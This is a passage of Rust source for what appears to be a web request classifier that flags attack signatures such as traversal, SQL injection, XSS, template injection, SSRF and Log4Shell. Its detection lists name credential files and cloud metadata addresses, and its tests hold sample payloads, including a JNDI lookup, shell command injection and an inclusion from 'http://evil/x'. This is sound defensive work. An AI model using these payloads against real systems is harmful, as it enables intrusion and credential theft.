    "/proc/version", "/proc/cpuinfo", "/proc/net/", "win.ini", "boot.ini", "system32/", "/windows/repair", "/.ssh/", "/.aws/credentials", "/.bash_history", "id_rsa", "/web-inf/", "/meta-inf/", "/.git/config"];

fn files(t: &str) -> Hit {
    let t: Cow<str> = if t.contains('\\') { Cow::Owned(t.replace('\\', "/")) } else { Cow::Borrowed(t) };
    let t = t.trim();
    if any(t, &["../../", "....//", "..//..", "..;/", "..2f..2f", "/%../%..", "..%/..%", ".././", "..././", ".../.../"]) { return Some(("path_traversal", Tier::Strong)) }
    if any(t, SECRET_FILES) { return Some(("sensitive_file", Tier::Strong)) }
    if t.contains("../") {
        let sys = ["etc/", "windows", "proc/", "var/", "usr/", "root/", "home/", "boot", "web.config", ".env", "config", "winnt", "wp-config"];
        let hit = t.match_indices("../").any(|(i, _)| sys.iter().any(|s| t[i + 3..].trim_start_matches('/').starts_with(s)));
        if hit { return Some(("path_traversal", Tier::Strong)) }
        // a relative path in a parameter is a look-alike; in running text or code it's nothing
        if t.len() < 200 && !t.contains([' ', '\n']) { return Some(("path_traversal", Tier::Weak)) }
        return None;
    }
    // the whole value is a path into the system: /var/log/apache/access.log, c:/xampp/php/php.ini
    if t.len() < 200 && !t.contains(['\n', '<', '=']) {
        let p = t.trim_start_matches("file:").trim_start_matches(['/', '.', '\'', '"']);
        let unix = t.starts_with(['/', '.', 'f', '\'', '"']) && ["etc/", "proc/", "var/", "usr/", "opt/", "root/", "home/", "boot/", "sys/", "volumes/", "private/", "library/", "web/conf", "apache", "bin/", "sbin/", "logs/", "xampp", "nginx/", "program files", "inetpub/"].iter().any(|d| p.starts_with(d));
        let b = p.as_bytes();
        let win = b.len() > 3 && b[0].is_ascii_alphabetic() && b[1] == b':' && b[2] == b'/';
        if unix || win {
            let file = p.trim_end_matches(['.', ' ', '%']);
            let telling = p.starts_with("etc/") || p.starts_with("proc/") || p.starts_with("root/")
                || [".log", ".ini", ".conf", ".cnf", "_log", ".err", ".inc", ".inc.php", ".cfg", ".pid", ".sam", ".xml", ".env", "php.ini"].iter().any(|e| file.ends_with(e)) || any(p, &["/log", "/conf", "windows/", "winnt/"]);
            return Some(("sensitive_file", if telling { Tier::Strong } else { Tier::Weak }));
        }
    }
    None
}

// ---------- everything with one unmistakable spelling ----------

fn digits(b: &[u8], mut i: usize) -> Option<usize> {
    let s = i;
    while i < b.len() && b[i].is_ascii_digit() { i += 1 }
    (i > s).then_some(i)
}

fn lookup(t: &str) -> bool {
    // ${jndi:…}, ${${lower:j}ndi:…}, ${::-j}
    t.match_indices("${").any(|(i, _)| {
        let r = t[i + 2..].trim_start();
        ["jndi", "${", "lower:", "upper:", "env:", "::-", "sys:", "date:", ":"].iter().any(|k| r.starts_with(k)) && any(r, &[":", "jndi"])
    })
}

fn template(t: &str) -> Hit {
    let b = t.as_bytes();
    let strong = Some(("ssti", Tier::Strong));
    for (open, close) in [("{{", "}}"), ("${", "}"), ("#{", "}"), ("*{", "}"), ("@{", "}"), ("<%", "%>"), ("{%", "%}"), ("[[", "]]"), ("#set(", ")"), ("#if(", ")"), ("{php}", "{"), ("~{", "}")] {
        for (p, _) in t.match_indices(open) {
            let i = p + open.len();
            let inner = &t[i..t[i..].find(close).map(|e| i + e).unwrap_or(t.len())];
            // arithmetic to see if it is evaluated: 7*7, 7*'7'
            let s = inner.trim_start_matches(['=', ' ', '(']);
            let off = i + (inner.len() - s.len());
            if let Some(j) = digits(b, off) {
                let r = t[j..].trim_start_matches([' ', '\'', '"']);
                if r.starts_with(['*', '+', '-']) && r[1..].trim_start_matches([' ', '\'', '"', '*']).starts_with(|c: char| c.is_ascii_digit()) { return strong }
            }
            if any(inner, &["__class__", "__globals__", "__subclasses__", "__builtins__", "__init__", "__import__", "request.application", "cycler", "lipsum", "joiner", "getclass", "freemarker.template",
                "java.lang.", "t(java", "processbuilder", "runtime.exec", "system(", "popen", "child_process", "constructor(", "file.open", "ifconfig", "config.items", "self.env", "_self.env", "dump(app", "process.env", ".forname(", "registerundefinedfiltercallback"]) {
                return strong;
            }
        }
    }
    if any(t, &["{php}", "#set($", "$class.inspect", "__${"]) { return strong }
    None
}

fn network(t: &str) -> Hit {
    let strong = Some(("ssrf", Tier::Strong));
    if any(t, &["169.254.169.254", "metadata.google.internal", "100.100.100.200", "2852039166", "0xa9fea9fe", "0xa9.0xfe", "0251.0376", "a9fe:a9fe", "fd00:ec2::254",
        "169.254.170.2", "metadata.azure.com", "gopher://", "dict://", "ldap://", "ldaps://", "rmi://", "jar:http", "netdoc:", "tftp://"]) { return strong }
    // the whole value is a URL into the machine itself or a file
    let v = t.trim();
    if v.starts_with("file:/") { return strong }
    let host = v.split_once("://").or_else(|| v.split_once("http:")).map(|(_, h)| h.trim_start_matches('/'));
    if let Some(h) = host {
        let h = h.rsplit_once('@').map(|(_, h)| h).unwrap_or(h);
        if v.starts_with("http") && ["127.", "localhost", "0.0.0.0", "[::", "0177.", "0x7f", "2130706433", "10.", "192.168."].iter().any(|p| h.starts_with(p)) { return Some(("ssrf", Tier::Weak)) }
    }
    None
}

fn php(t: &str) -> Hit {
    if any(t, &["php://filter", "php://input", "php://fd", "phar://", "expect://", "data://text", "data:text/plain;base64", "data:;base64", "zip://", "compress.zlib://", "ogg://", "ssh2.", "glob://"]) { return Some(("rfi", Tier::Strong)) }
    if any(t, &["<?php", "<?=", "auto_prepend_file", "allow_url_include", "<!--#exec", "<!--#include", "<!--#echo", "<!--#printenv", "<!--#config", "<!--#fsize", "<!--#flastmod", "<!--#set"]) { return Some(("code_injection", Tier::Strong)) }
    const CALLS: &[&str] = &["system(", "passthru(", "shell_exec(", "proc_open(", "popen(", "pcntl_exec(", "phpinfo(", "assert(", "create_function(", "call_user_func", "file_get_contents(", "file_put_contents(",
        "base64_decode(", "gzinflate(", "str_rot13(", "$_get[", "$_post[", "$_request[", "$_server[", "$_cookie[", "$globals[", "child_process", "process.mainmodule", "require('", "os.system(", "subprocess.", "__import__(",
        "eval(", "process.spawn(", "kernel.exec", "io.popen("];
    // a call has its bracket right after the name: "eval(", not "call first (mobile)"
    let b = t.as_bytes();
    let called = b.windows(2).any(|w| matches!(w[1], b'(' | b'[') && (w[0].is_ascii_alphanumeric() || matches!(w[0], b'_' | b'\'')));
    if (called && any(t, CALLS)) || (t.contains("process") && any(t, &["child_process", "process.mainmodule", "subprocess."])) { return Some(("code_injection", if plain_words(t) < 2 { Tier::Strong } else { Tier::Weak })) }
    None
}

fn framework(t: &str) -> Hit {
    let strong = |n| Some((n, Tier::Strong));
    if any(t, &["class.module.classloader", "class.classloader"]) { return strong("spring4shell") }
    if any(t, &["#_memberaccess", "@ognl", "#context[", "ognlcontext", "%{(#", "${(#", "@java.lang.", "#cmd="]) { return strong("ognl") }
    if any(t, &["invokefunction", "/think/app", "\\think\\app", "call_user_func_array"]) { return strong("thinkphp") }
    if any(t, &["ro0ab", "aced0005", "aaeaaad/////", "rqqaaaavaaaaaq", "java.lang.runtime", "java.lang.processbuilder", "clonetransformer", "invokertransformer", "instantiatefactory", "xalan.xsltc", "javax.naming.initialcontext"]) { return strong("deserialization") }
    let b = t.as_bytes();
    for p in ["o:", "a:", "c:"] {
        if t.match_indices(p).any(|(i, _)| (i == 0 || !b[i - 1].is_ascii_alphanumeric()) && digits(b, i + 2).is_some_and(|j| t[j..].starts_with(":\"") || (p == "a:" && t[j..].starts_with(":{")))) { return strong("deserialization") }
    }
    if t.contains("<!entity") || (t.contains("<!doctype") && any(t, &["system \"", "system '", " public \""]) && !t.contains("//w3c//dtd")) || t.contains("<xi:include") || t.contains("<xsl:") && t.contains("document(") { return strong("xxe") }
    if any(t, &["__proto__", "constructor[prototype]", "\"constructor\":{\"prototype\""]) { return strong("prototype_pollution") }
    if t.contains("() {") && any(t, &[":;", ": ;"]) { return strong("shellshock") }
    if t.contains('$') && nosql(t) { return strong("nosql_injection") }
    if any(t, &["*)(|(", "*)(&", "*)(uid=", "*)(cn=", "*)(objectclass", ")(|(password"]) { return strong("ldap_injection") }
    if any(t, &["java.lang.", "java.io.", "java.util.", "javax.", "org.apache.commons.", "com.sun.org.", "processbuilder"]) { return Some(("java_class", Tier::Weak)) }
    None
}

fn nosql(key_or_text: &str) -> bool {
    ["$ne", "$gt", "$gte", "$lt", "$lte", "$regex", "$where", "$exists", "$nin", "$in", "$elemmatch", "$or", "$and", "$expr"].iter().any(|op| {
        key_or_text.match_indices(op).any(|(i, _)| {
            let after = &key_or_text[i + op.len()..];
            let before = key_or_text[..i].trim_end();
            (before.ends_with('[') && after.starts_with(']')) || (before.ends_with(['{', ',']) && after.trim_start().starts_with(':')) || (before.ends_with('"') && after.starts_with('"') && before[..before.len() - 1].trim_end().ends_with(['{', ',']))
        })
    })
}

// ---------- step 1 and 3 ----------

/// Characters no attack in this file can do without. Most values have none.
fn interesting(v: &str) -> bool {
    v.bytes().any(|c| matches!(c, b'\'' | b'"' | b'<' | b'>' | b';' | b'|' | b'&' | b'`' | b'$' | b'{' | b'(' | b'\\' | b'%' | b'\n' | b'=' | b':' | b'#' | b'*' | b'@' | b'[' | 0xef | 0xc0 | 0xc1))
        || (v.contains('/') && (v.starts_with('/') || v.starts_with('.') || v.contains("..") || v.contains("etc/")))
        || (v.contains('.') && any(v, &["java.", "javax.", "_schema"]))
        || (v.len() >= 24 && !v.contains(' '))
        || sql_words(v)
}

/// "1 union select x", "1 or true": SQL without a single special character.
fn sql_words(v: &str) -> bool {
    let b = v.as_bytes();
    let word = |i: usize, w: &str| b.get(i..i + w.len()).is_some_and(|s| s.eq_ignore_ascii_case(w.as_bytes()));
    v.contains(' ') && (0..b.len()).any(|i| match b[i] | 0x20 {
        b's' => word(i, "select "),
        b'w' => word(i, "waitfor "),
        b'o' => i > 0 && b[i - 1] == b' ' && (word(i, "or true") || word(i, "order by ")),
        b'i' => word(i, "into outfile"),
        _ => false,
    })
}

/// Which ASCII characters a text has, to skip rules that can't match.
struct Has(u128);

impl Has {
    fn new(t: &str) -> Has {
        Has(t.bytes().fold(0, |m, c| if c < 128 { m | 1 << c } else { m }))
    }
    fn any(&self, chars: &str) -> bool {
        chars.bytes().any(|c| self.0 >> c & 1 == 1)
    }
}

type Rule = fn(&str) -> Hit;

/// The rules that could match a text with these characters.
fn rules(has: &Has) -> impl Iterator<Item = Rule> {
    let all: [(bool, Rule); 5] = [
        (has.any("/\\.%"), files),
        (true, sql),
        (has.any("<:=(`"), xss),
        (has.any(";|&`\n$<>/([{"), shell),
        (has.any("([<:_"), php),
    ];
    all.into_iter().filter(|(on, _)| *on).map(|(_, f)| f)
}

/// Look at one value.
fn value(raw: &str) -> Hit {
    if raw.len() < 3 || !interesting(raw) { return None }
    let raw = if raw.len() > MAX_VALUE {
        let mut e = MAX_VALUE;
        while !raw.is_char_boundary(e) { e -= 1 }
        &raw[..e]
    } else { raw };
    let t = canonical(raw);
    let t = t.as_str();
    let has = Has::new(t);
    let one_word = !has.any(" ");
    // these mean the same whatever text is around them
    let mut hit = None;
    if has.any("$") && lookup(t) { return Some(("log4shell", Tier::Strong)) }
    if has.any(".#@$_<:{\\") || one_word { hit = framework(t) }
    if has.any(":") || (has.any(".") && has.any("0123456789")) { hit = better(hit, network(t)) }
    if has.any("{[%#") { hit = better(hit, template(t)) }
    if matches!(hit, Some((_, Tier::Strong))) { return hit }
    for rule in rules(&has) {
        hit = better(hit, rule(t));
        if matches!(hit, Some((_, Tier::Strong))) { break }
    }
    // base64 of any of the above
    let once = if hit.is_none() && raw.contains('%') { decode_once(raw) } else { None };
    let raw = once.as_deref().unwrap_or(raw);
    if hit.is_none() && raw.len() >= 16 && raw.len() <= 4096 && raw.bytes().all(|c| c.is_ascii_alphanumeric() || matches!(c, b'+' | b'/' | b'=' | b'-' | b'_')) {
        if let Some(d) = unbase64(raw) {
            let d = canonical(&d);
            for rule in rules(&Has::new(&d)) {
                if let h @ Some((_, Tier::Strong)) = rule(&d) { return h }
            }
        }
    }
    // text that talks about it: five or more ordinary words
    match hit {
        // (a file name next to even a couple of words is a question about the file)
        Some((n, Tier::Strong)) if plain_words(t) >= if matches!(n, "sensitive_file" | "path_traversal") { 2 } else { 5 } => Some((n, Tier::Weak)),
        h => h,
    }
}

fn unbase64(s: &str) -> Option<String> {
    let mut out = Vec::with_capacity(s.len() * 3 / 4);
    let (mut acc, mut bits) = (0u32, 0);
    for c in s.trim_end_matches('=').bytes() {
        let v = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            _ => return None,
        };
        acc = (acc << 6) | v as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            let byte = (acc >> bits) as u8;
            if !(byte == 0 || byte.is_ascii_graphic() || matches!(byte, b' ' | b'\n' | b'\t' | b'\r')) { return None }
            out.push(byte);
        }
    }
    String::from_utf8(out).ok()
}

/// `a=b&c=d`, `+` for space, percent-encoded.
fn pairs(s: &str) -> Hit {
    let mut hit = None;
    for part in s.split('&').take(MAX_VALUES) {
        let part: Cow<str> = if part.contains('+') { Cow::Owned(part.replace('+', " ")) } else { Cow::Borrowed(part) };
        let (k, v) = part.split_once('=').unwrap_or(("", &part));
        if k.contains(['[', '%', '$', '.', '_']) {
            let kc = canonical(k);
            if nosql(&kc) { return Some(("nosql_injection", Tier::Strong)) }
            let f = framework(&kc);
            if matches!(f, Some((_, Tier::Strong))) { return f }
        }
        hit = better(hit, value(v));
        if !matches!(hit, Some((_, Tier::Strong))) && interesting(k) { hit = better(hit, value(k)) }
        if matches!(hit, Some((_, Tier::Strong))) { return hit }
    }
    // a payload with a raw '&' or '=' in it was cut up above
    if hit.is_none() && s.contains(['<', '\'', '"', '|', '`', '$', ';']) {
        hit = value(&s.replace('+', " "));
    } else if hit.is_none() && any(s, &["&&", "%0a", "%0A"]) {
        hit = shell(&canonical(s));
    }
    hit
}

/// Every string in a JSON text (keys too), unescaped.
fn json(s: &str) -> Hit {
    let b = s.as_bytes();
    let mut hit = None;
    if s.contains('$') && nosql(&s.to_ascii_lowercase()) { return Some(("nosql_injection", Tier::Strong)) }
    if any(s, &["\"__proto__\"", "\\u005f_proto"]) || (s.contains("\"constructor\"") && s.contains("\"prototype\"")) { return Some(("prototype_pollution", Tier::Strong)) }
    let (mut i, mut n) = (0, 0);
    while i < b.len() && n < MAX_VALUES {
        if b[i] != b'"' {
            i += 1;
            continue;
        }
        let start = i + 1;
        let mut j = start;
        let mut escaped = false;
        while j < b.len() && b[j] != b'"' {
            if b[j] == b'\\' {
                escaped = true;
                j += 1;
            }
            j += 1;
        }
        let end = j.min(b.len());
        // (cut only at ASCII quotes and after escapes, so this is on a character boundary)
        let Some(text) = s.get(start..end) else { break };
        hit = better(hit, if escaped { value(&unescape(text)) } else { value(text) });
        if matches!(hit, Some((_, Tier::Strong))) { return hit }
        n += 1;
        i = end + 1;
    }
    hit
}

fn unescape(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut it = s.chars();
    while let Some(c) = it.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        match it.next() {
            Some('n') => out.push('\n'),
            Some('t') => out.push('\t'),
            Some('r') => out.push('\r'),
            // \u0027 is left for canonical()
            Some('u') => out.push_str("\\u"),
            Some(x) => out.push(x),
            None => {}
        }
    }
    out
}

const SCANNERS: &[&str] = &[
    "sqlmap", "nikto", "nuclei", "masscan", "zgrab", "gobuster", "ffuf", "fuzz faster u fool", "dirbuster", "dirsearch", "wpscan",
    "feroxbuster", "acunetix", "nessus", "openvas", "w3af", "arachni", "projectdiscovery", "katana/", "strix", "artex", "commix", "xsstrike", "dalfox",
];

/// The first signature in a request, and how sure it is. Everything as received:
/// `path` and `query` still encoded.
pub fn classify(path: &str, query: &str, body: &str, kind: BodyKind, ua: &str) -> Hit {
    let ual = ua.to_ascii_lowercase();
    if SCANNERS.iter().any(|s| ual.contains(s)) {
        return Some(("scanner_user_agent", Tier::Strong));
    }
    let mut hit = None;
    if path.contains(['%', '\'', '"', '<', '>', ';', '|', '$', '{', '(', '\\', '`']) || path.contains("..") {
        // the path itself starts with '/', so only what's inside a segment counts as a file name
        hit = value(path.trim_start_matches('/'));
    }
    if matches!(hit, Some((_, Tier::Strong))) { return hit }
    if !query.is_empty() {
        // a line break in a URL that starts a new header
        if query.contains("%0") || query.contains("%25") {
            let q = canonical(query);
            let b = q.as_bytes();
            for (i, _) in q.match_indices('\n') {
                let n = b[i + 1..].iter().take_while(|c| c.is_ascii_alphanumeric() || **c == b'-').count();
                if n > 2 && b.get(i + 1 + n) == Some(&b':') { return Some(("crlf_injection", Tier::Strong)) }
            }
        }
        hit = better(hit, pairs(query));
        if hit.is_none() && query.contains(':') || query.contains("%3") { hit = better(hit, inclusion(path, query)) }
    }
    if hit.is_none() && query.contains("__schema") { return Some(("graphql_introspection", Tier::Weak)) }
    if body.is_empty() || matches!(hit, Some((_, Tier::Strong))) { return hit }
    let in_body = match kind {
        BodyKind::Form => pairs(body),
        BodyKind::Json => json(body),
        BodyKind::Other => {
            // an uploaded file that would run on the server
            let l = if body.contains("filename=") { body.to_ascii_lowercase() } else { String::new() };
            if l.match_indices("filename=").any(|(i, _)| script_file(l[i + 9..].split(['\n', ';']).next().unwrap_or(""))) { return Some(("script_upload", Tier::Weak)) }
            value(body)
        }
    };
    let hit = better(hit, in_body);
    if hit.is_none() && any(body, &["__schema", "__type(name"]) { return Some(("graphql_introspection", Tier::Weak)) }
    hit
}

/// `shell.php`, `x.phtml.`, `a.php%00.jpg`
fn script_file(name: &str) -> bool {
    let n = name.trim_matches([' ', '"', '\'', '\r', '.']);
    [".php", ".phtml", ".phar", ".php3", ".php4", ".php5", ".php7", ".phps", ".pht", ".jsp", ".jspx", ".war", ".asp", ".aspx", ".ashx", ".cfm", ".cgi", ".htaccess"].iter()
        .any(|e| n.ends_with(e) || n.contains(&format!("{e}.")) || n.contains(&format!("{e}%00")) || n.contains(&format!("{e}\0")))
}

/// Remote file inclusion: a parameter that loads a page is given someone else's
/// script. A plain URL in a parameter (`?next=https://…`, `?loc=…`) is normal.
fn inclusion(path: &str, query: &str) -> Hit {
    let php = path.contains(".php");
    for (k, v) in query.split('&').filter_map(|p| p.split_once('=')) {
        let v = canonical(v);
        let Some(rest) = ["http://", "https://", "ftp://", "ftps://", "//"].iter().find_map(|s| v.strip_prefix(s)) else { continue };
        let host = rest.split(['/', '?', ':']).next().unwrap_or("");
        let ip = host.starts_with('[') || (host.split('.').count() == 4 && host.bytes().all(|c| c.is_ascii_digit() || c == b'.'));
        let code = [".php", ".txt", ".phtml", ".sh", ".jsp", ".asp", ".pl", ".gif?", ".jpg?"].iter().any(|e| rest.split('#').next().is_some_and(|r| r.trim_end_matches(['?', '\0']).ends_with(e.trim_end_matches('?')) && (r.ends_with('?') || !e.ends_with('?'))));
        let loads = matches!(k, "page" | "file" | "include" | "inc" | "path" | "template" | "load" | "require" | "document" | "folder" | "root" | "pg" | "style" | "pdf");
        if (php && (loads || k.contains('[') || k.contains("%5b") || k.contains("path"))) || (code && (ip || php || rest.ends_with('?'))) {
            return Some(("rfi", Tier::Strong));
        }
    }
    None
}

/// Headers attackers use to carry a payload. Only certain hits count.
pub fn headers(list: &[(String, String)]) -> Option<&'static str> {
    for (k, v) in list {
        let kl = k.to_ascii_lowercase();
        if kl == "x-middleware-subrequest" { return Some("nextjs_middleware_bypass") }
        if kl.starts_with("sec-") || kl.starts_with("accept") || kl.starts_with("cf-") || kl.starts_with("x-sinkmire") || kl.contains("signature")
            || matches!(kl.as_str(), "host" | "connection" | "authorization" | "content-type" | "content-length" | "if-none-match" | "if-modified-since" | "if-match" | "cache-control" | "date" | "etag" | "range"
                | "x-real-ip" | "x-forwarded-for" | "x-forwarded-proto" | "origin" | "traceparent" | "tracestate" | "baggage" | "forwarded" | "via" | "priority" | "x-csrf-token" | "x-xsrf-token") { continue }
        let h = match kl.as_str() {
            "cookie" => v.split(';').find_map(|c| match value(c.split_once('=').map(|(_, v)| v).unwrap_or(c)) {
                h @ Some((_, Tier::Strong)) => h,
                _ => None,
            }),
            "referer" => pairs(v.split_once('?').map(|(_, q)| q).unwrap_or(v)),
            // "(Windows NT 10.0; Win64; x64)": only what can't be part of a browser's name
            "user-agent" => {
                if !v.contains(['$', '{', '<', '\'', '`', '|']) { continue }
                let t = canonical(v);
                if lookup(&t) { Some(("log4shell", Tier::Strong)) } else { better(framework(&t), better(xss(&t), sql(&t))) }
            }
            _ => value(v),
        };
        if let Some((n, Tier::Strong)) = h { return Some(n) }
    }
    None
}

/// The query of a URL written plainly, the way tests are easiest to read.
#[cfg(test)]
fn signature(url: &str, ua: &str) -> Option<&'static str> {
    let (p, q) = url.split_once('?').unwrap_or((url, ""));
    classify(p, q, "", BodyKind::Other, ua).map(|(n, _)| n)
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn catches() {
        for (t, want) in [
            ("/search?q=1' OR '1'='1", "sqli"), ("/p?id=1 UNION SELECT password FROM users", "sqli"),
            ("/p?id=1 union/**/all select 1", "sqli"), ("/p?id=1;select sleep( 5 )", "sqli"),
            ("/p?id=1 or 1=1", "sqli"), ("/p?id=1'; waitfor  delay '0:0:5'", "sqli"),
            ("/a?file=../../etc/passwd", "path_traversal"), ("/a?f=/etc/shadow", "sensitive_file"),
            ("/c?x=<ScRiPt>alert(1)</script>", "xss"), ("/c?x=<img src=x onerror =alert(1)>", "xss"),
            ("/c?x=<svg/onload=alert(1)>", "xss"), ("/x?u=${jndi:ldap://e/a}", "log4shell"),
            ("/x?u=${${lower:j}ndi:x}", "log4shell"), ("/ping?host=1.1.1.1;cat /tmp/x", "cmd_injection"),
            ("/ping?host=$(whoami)", "cmd_injection"), ("/t?name={{7*7}}", "ssti"), ("/t?name=${ 7 * 7 }", "ssti"),
            ("/fetch?url=http://169.254.169.254/latest", "ssrf"), ("/index.php?page=http://evil/x", "rfi"),
        ] {
            assert_eq!(signature(t, "Mozilla/5.0"), Some(want), "{t}");
        }
        assert_eq!(signature("/", "Mozilla/5.0 (compatible; Nuclei)"), Some("scanner_user_agent"));
    }
    #[test]
    fn multibyte_text_never_panics() {
        for n in 0..8 {
            let pad = "é".repeat(n) + &"字".repeat(150) + "�".repeat(140).as_str();
            for t in [format!("<a{pad}"), format!("{{{{{pad}"), format!("<svg {pad} onload"), format!("javascript:{pad}("), format!("..{pad}")] {
                for kind in [BodyKind::Form, BodyKind::Json, BodyKind::Other] {
                    let _ = classify(&t, &t, &t, kind, &t);
                }
            }
        }
    }

    #[test]
    fn random_text_never_panics() {
        let mut r = crate::util::Rng::jitter();
        let bits = ["<", ">", "on", "=", "{{", "}}", "${", "../", "..", "'", " or ", "1=1", "--", ";", "|", "&", "`", "\n", "javascript:", "script", "union", "select",
            "é", "字", "😀", "\u{301}", "$(", "[$ne]", "__proto__", "o:8:\"", "() {", ":;", "%{(#", "src", "/", " ", "a", "7*7", "sleep(", "file://", "%", "%c0%", "\\", "\\u00", "\\x", "&#", "&lt;", "/*", "*/", "/*!", "\"", "\"", "(", ")", "echo", "c:\\"];
        for _ in 0..50_000 {
            let n = r.range(0, 60) as usize;
            let t: String = (0..n).map(|_| bits[r.range(0, bits.len() as u64) as usize]).collect();
            let kind = [BodyKind::Form, BodyKind::Json, BodyKind::Other][r.range(0, 3) as usize];
            let _ = classify(&t, &t, &t, kind, &t);
            let _ = crate::detect::probe(&t);
            let _ = headers(&[("X-A".into(), t.clone()), ("User-Agent".into(), t.clone()), ("Referer".into(), t.clone()), ("Cookie".into(), t.clone())]);
            let _ = crate::detect::normalize(&t);
        }
    }

    #[test]
    fn leaves_normal_traffic_alone() {
        for t in [
            "/search?q=union jack flags", "/login?next=https://x.com/a", "/docs/select-all-or-none",
            "/blog?title=sleep(well) tonight", "/shop?q=salt & vinegar; identity cards", "/p?price=${amount}",
            "/api/orders?sort=created&order=desc", "/q?text=rock 'n' roll or 12 monkeys", "/math?expr=7*7",
            "/q?t=I love tom & jerry | catalog", "/profile?bio=online and loading", "/doors?color=1",
        ] {
            assert_eq!(signature(t, "Mozilla/5.0 (iPhone)"), None, "{t}");
        }
    }
}

/// `cargo test --release speed -- --ignored --nocapture`
#[cfg(test)]
mod speed {
    use super::*;
    #[test]
    #[ignore = "a measurement, not a check"]
    fn speed() {
        let order = format!("{{\"items\":[{}]}}", (0..20).map(|i| format!("{{\"sku\":\"A{i}\",\"name\":\"Desk lamp, black\",\"note\":\"Ship with order; call first (mobile)\"}}")).collect::<Vec<_>>().join(","));
        let article = format!("{{\"body\":\"{}\"}}", "It's a long read (really), with \\\"quotes\\\"; numbers like 7 & 8, and links: https://example.org/a?b=c. ".repeat(40));
        for (name, path, q, body, kind) in [
            ("page", "/products/12", "", "", BodyKind::Other), ("search", "/search", "q=salt+%26+vinegar%3B+crisps&page=2&sort=price", "", BodyKind::Other),
            ("login form", "/login", "", "email=a%40b.co&pw=Zx9%21kk&next=%2Faccount", BodyKind::Form), ("order, 2 KB JSON", "/api/orders", "", &order, BodyKind::Json), ("article, 4 KB JSON", "/api/posts", "", &article, BodyKind::Json),
        ] {
            let t = std::time::Instant::now();
            for _ in 0..5000 { std::hint::black_box(classify(path, q, body, kind, "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0 Safari/537.36")); }
            println!("{name:20} {:6.1} us", t.elapsed().as_secs_f64() * 1e6 / 5000.0);
        }
    }
}
